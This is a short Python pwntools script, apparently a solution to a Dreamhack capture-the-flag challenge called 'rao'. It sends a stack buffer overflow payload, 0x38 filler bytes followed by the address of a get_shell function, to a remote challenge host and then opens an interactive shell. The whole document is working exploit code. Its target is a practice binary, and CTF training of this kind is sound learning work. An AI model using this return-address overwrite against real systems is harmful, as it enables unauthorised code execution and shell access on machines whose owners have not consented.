from pwn import *

#p = process('./rao')
p = remote('host1.dreamhack.games', 16369)
context(arch='amd64', os='linux')
e = ELF('./rao')
symbol = e.symbols['get_shell']

payload = b'A'*0x38 + p64(symbol) 

p.sendlineafter(b': ', payload)
p.interactive()
